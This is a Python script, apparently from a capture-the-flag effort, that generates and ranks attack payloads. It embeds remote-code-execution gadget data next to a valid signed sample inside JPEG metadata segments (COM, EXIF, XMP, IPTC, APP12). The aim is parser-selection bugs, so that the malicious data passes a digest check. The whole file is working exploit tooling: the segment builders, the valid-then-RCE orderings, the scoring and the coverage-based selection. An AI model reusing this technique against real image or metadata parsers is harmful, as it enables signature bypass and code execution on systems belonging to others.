#!/usr/bin/env python3
"""Build a compact queue for JPEG COM/EXIF/XMP/IPTC metadata parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-jpeg-metadata-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def segment(marker: int, data: bytes) -> bytes:
    if len(data) > 65533:
        raise ValueError("JPEG segment too large")
    return b"\xff" + bytes([marker]) + struct.pack(">H", len(data) + 2) + data


def app0() -> bytes:
    return segment(0xE0, b"JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00")


def tiff_ascii(tags: list[tuple[int, bytes]]) -> bytes:
    header = b"II*\x00\x08\x00\x00\x00"
    entry_count = len(tags)
    data_offset = 8 + 2 + 12 * entry_count + 4
    entries = []
    blobs = []
    cursor = data_offset
    for tag, raw in tags:
        value = raw.replace(b"\x00", b" ") + b"\x00"
        if len(value) <= 4:
            packed_value = value.ljust(4, b"\x00")
        else:
            packed_value = struct.pack("<I", cursor)
            blobs.append(value)
            cursor += len(value)
        entries.append(struct.pack("<HHI4s", tag, 2, len(value), packed_value))
    return header + struct.pack("<H", entry_count) + b"".join(entries) + struct.pack("<I", 0) + b"".join(blobs)


def xml_escape(value: bytes) -> bytes:
    return value.replace(b"&", b"&amp;").replace(b"<", b"&lt;").replace(b">", b"&gt;").replace(b'"', b"&quot;")


def iptc_record(dataset: int, value: bytes) -> bytes:
    if len(value) > 32767:
        raise ValueError("IPTC value too large")
    return b"\x1c\x02" + bytes([dataset]) + struct.pack(">H", len(value)) + value


def photoshop_resource(resource_id: int, data: bytes) -> bytes:
    name = b"\x00"
    if len(name) % 2:
        name += b"\x00"
    padded = data + (b"\x00" if len(data) % 2 else b"")
    return b"8BIM" + struct.pack(">H", resource_id) + name + struct.pack(">I", len(data)) + padded


def meta_segment(segment_kind: str, label: str, text: bytes) -> bytes:
    label_b = label.encode("ascii", errors="ignore")[:32] or b"cucumber"
    if segment_kind == "com":
        return segment(0xFE, label_b + b"\n" + text)
    if segment_kind == "exif":
        tiff = tiff_ascii([(0x010E, text), (0x0131, label_b), (0x8298, b"cucumber-farm")])
        return segment(0xE1, b"Exif\x00\x00" + tiff)
    if segment_kind == "xmp":
        xmp = (
            b'<?xpacket begin=" "?><x:xmpmeta xmlns:x="adobe:ns:meta/" '
            b'xmlns:cucumber="https://chal3.teagod.tech/cucumber"><rdf:RDF>'
            b"<rdf:Description><cucumber:record>"
            + xml_escape(text)
            + b"</cucumber:record><cucumber:label>"
            + xml_escape(label_b)
            + b"</cucumber:label></rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end=\"w\"?>"
        )
        return segment(0xE1, b"http://ns.adobe.com/xap/1.0/\x00" + xmp)
    if segment_kind == "iptc":
        data = iptc_record(5, label_b) + iptc_record(105, b"cucumber-farm") + iptc_record(120, text)
        return segment(0xED, b"Photoshop 3.0\x00" + photoshop_resource(0x0404, data))
    if segment_kind == "app12":
        return segment(0xEC, b"Ducky\x00" + label_b + b"\x00" + text)
    raise ValueError(f"unknown JPEG segment kind {segment_kind}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    if value_mode == "lines":
        return b"\n".join(name.encode("ascii") + b"=" + value for name, value in fields)
    if value_mode == "semicolon":
        return b";".join(name.encode("ascii") + b":" + value for name, value in fields)
    if value_mode == "nullsep":
        return b"\x00".join(name.encode("ascii") + b"=" + value for name, value in fields)
    raise ValueError(f"unknown JPEG metadata value mode {value_mode}")


def make_jpeg(meta_segments: list[bytes], placement: str) -> bytes:
    soi = b"\xff\xd8"
    eoi = b"\xff\xd9"
    if placement == "after_soi":
        return soi + b"".join(meta_segments) + app0() + eoi
    if placement == "after_app0":
        return soi + app0() + b"".join(meta_segments) + eoi
    if placement == "split_app0":
        mid = max(1, len(meta_segments) // 2)
        return soi + b"".join(meta_segments[:mid]) + app0() + b"".join(meta_segments[mid:]) + eoi
    raise ValueError(f"unknown JPEG metadata placement {placement}")


def add_row(
    rows: list[tuple[str, str, str, str, str, bytes]],
    pattern: str,
    fieldset: str,
    segment_kind: str,
    value_mode: str,
    placement: str,
    groups: list[list[tuple[str, bytes]]],
) -> None:
    segments = [meta_segment(segment_kind, f"{pattern}_{idx}", fields_text(group, value_mode)) for idx, group in enumerate(groups)]
    rows.append((pattern, fieldset, segment_kind, value_mode, placement, make_jpeg(segments, placement)))


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    segment_kind = str(rec.get("segment_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    placement = str(rec.get("placement", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if segment_kind in {"exif", "xmp", "iptc"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    if placement in {"after_soi", "split_app0"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"segment_kind:{rec.get('segment_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        f"placement:{rec.get('placement')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    segment_kinds = ["com", "exif", "xmp", "iptc", "app12"]
    value_modes = ["lines", "semicolon", "nullsep"]
    placements = ["after_soi", "after_app0", "split_app0"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, str, bytes]] = []

    for segment_kind in segment_kinds:
        for value_mode in value_modes:
            for placement in placements:
                for fieldset, payload_key, digest_key in fieldsets:
                    valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                    rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                    add_row(rows, "jpeg_segments_valid_then_rce", fieldset, segment_kind, value_mode, placement, [valid_fields, rce_fields])
                    add_row(rows, "jpeg_segments_rce_then_valid", fieldset, segment_kind, value_mode, placement, [rce_fields, valid_fields])
                    add_row(rows, "jpeg_duplicate_fields_valid_then_rce", fieldset, segment_kind, value_mode, placement, [[*valid_fields, *rce_fields]])
                    add_row(
                        rows,
                        "jpeg_active_next_split",
                        fieldset,
                        segment_kind,
                        value_mode,
                        placement,
                        [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest), ("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                    )
                    add_row(
                        rows,
                        "jpeg_index_one_split",
                        fieldset,
                        segment_kind,
                        value_mode,
                        placement,
                        [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest), (payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                    )
                add_row(rows, "jpeg_full_inner_segments_valid_then_rce", "inner", segment_kind, value_mode, placement, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
                add_row(rows, "jpeg_full_inner_duplicate_valid_then_rce", "inner", segment_kind, value_mode, placement, [[("Inner", valid_inner), ("Inner", rce_inner)]])
                add_row(rows, "jpeg_full_inner_active_next", "inner", segment_kind, value_mode, placement, [[("CurrentInner", valid_inner), ("NextInner", rce_inner), ("Active", b"next")]])
                add_row(rows, "jpeg_full_inner_index_one", "inner", segment_kind, value_mode, placement, [[("Inner0", valid_inner), ("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, segment_kind, value_mode, placement, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_jpeg_meta_{pattern_name}_{fieldset}_{segment_kind}_{value_mode}_{placement}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_jpeg_metadata",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "segment_kind": segment_kind,
                    "value_mode": value_mode,
                    "placement": placement,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in JPEG COM/EXIF/XMP/IPTC/APP12 metadata to target segment parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_jpeg_metadata_rank"] = idx
        rec["inner_jpeg_metadata_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "segment_kinds": {}, "value_modes": {}, "placements": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("segment_kinds", str(rec.get("segment_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("placements", str(rec.get("placement"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
